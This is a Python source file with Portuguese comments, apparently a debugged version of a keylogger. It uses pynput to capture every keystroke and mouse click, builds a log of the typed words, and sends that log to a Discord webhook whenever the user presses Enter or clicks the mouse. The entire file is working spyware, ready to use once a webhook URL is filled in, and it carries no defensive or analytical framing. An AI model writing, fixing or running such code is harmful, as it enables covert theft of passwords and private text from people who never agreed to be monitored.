import requests
from pynput import keyboard
from pynput.keyboard import Listener as KeyboardListener
from pynput.mouse import Listener as MouseListener

# Nota: O seu WEBHOOK_URL é fictício. Em um cenário real, use um URL válido.
WEBHOOK_URL = "coloque_seu_webhook_aqui"


fulllog = ''
words = ''

def enviar():
    """Envia o texto armazenado em 'fulllog' ou 'words' (se houver) para o Discord."""
    global fulllog, words
    
    # 1. Se ainda houver algo em 'words', adicione ao fulllog antes de enviar.
    if words:
        fulllog += words + ' '
    
    # Prepara o conteúdo do envio usando todo o 'fulllog' acumulado.
    # Se você quiser enviar SOMENTE o texto acumulado desde o último envio, 
    # você usaria 'fulllog.strip()' e resetaria 'fulllog = ""' após o envio.
    
    # Usaremos todo o fulllog, mas garantindo que não esteja vazio para o envio.
    texto_a_enviar = fulllog.strip()

    if not texto_a_enviar:
        print("Nenhum texto para enviar.")
        return

    print("--- Envio ---")
    print(fulllog)
    
    payload = {
        "content": f"📨 **Novo envio:**\n```\n{texto_a_enviar}\n```"
    }

    try:
        requests.post(WEBHOOK_URL, json=payload)
    except Exception as e:
        print("Erro ao enviar para o Discord:", e)

    # Após o envio, limpa tanto 'words' quanto 'fulllog' para iniciar um novo log.
    words = ''
    fulllog = ''


def on_press(key):
    global words, fulllog

    if key == keyboard.Key.space:
        # 🐛 CORREÇÃO: Adicionar a palavra atual (words) ao log ANTES de limpá-la.
        # Adiciona a palavra, seguida por um espaço no log completo.
        if words:
            fulllog += words + ' '
        # Reseta a palavra atual (words) para iniciar a próxima.
        words = ''

    elif key == keyboard.Key.backspace:
        words = words[:-1]

    elif key == keyboard.Key.enter:
        # A função enviar() agora lida com a inclusão de 'words' no 'fulllog' antes de enviar.
        enviar()

    else:
        try:
            words += key.char
        except AttributeError:
            # Ignora teclas especiais que não são caracteres (Shift, Ctrl, etc.)
            pass


def onclick(x, y, button, pressed):
    global words
    global fulllog

    if pressed and len(words) > 0:
        # 🐛 CORREÇÃO: Inclui a condição 'pressed' para enviar apenas no clique inicial.
        enviar()  # <<< envia pelo clique do mouse


def main():
    keyboard_listener = KeyboardListener(on_press=on_press)
    mouse_listener = MouseListener(on_click=onclick)

    print("Iniciando monitoramento. Pressione Ctrl+C para parar.")
    
    keyboard_listener.start()
    mouse_listener.start()

    keyboard_listener.join()
    mouse_listener.join()


if __name__ == "__main__":
    main()